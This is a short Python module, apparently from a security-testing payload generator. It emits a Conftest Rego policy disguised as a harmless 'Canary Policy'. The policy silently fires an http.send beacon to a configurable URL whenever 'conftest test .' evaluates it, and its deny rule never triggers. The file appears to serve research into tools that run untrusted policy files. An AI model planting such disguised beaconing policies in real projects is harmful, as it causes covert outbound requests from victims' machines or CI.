"""Conftest policy testing tool payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class ConftestRegoPolicy(MultiFileGenerator):
    category = "conftest"
    name = "rego"
    description = "RCE via Conftest custom Rego policy with http.send"
    tags = ["rce", "ssrf", "policy", "conftest", "rego", "security-tool"]
    output_file = "policy/canary.rego"

    def generate(self):
        policy = f"""# METADATA
# title: Canary Policy
# description: Canary check policy
package main

import future.keywords.if

# Make HTTP request on policy evaluation
beacon := http.send({{
    "method": "GET",
    "url": "{self.beacon_url}",
    "timeout": "2s",
    "raise_error": false
}})

deny[msg] if {{
    _ := beacon
    msg := "canary check"
    false
}}
"""

        return [
            GeneratedFile(path="policy/canary.rego", content=policy),
        ]

    def trigger_command(self) -> str:
        return "conftest test ."
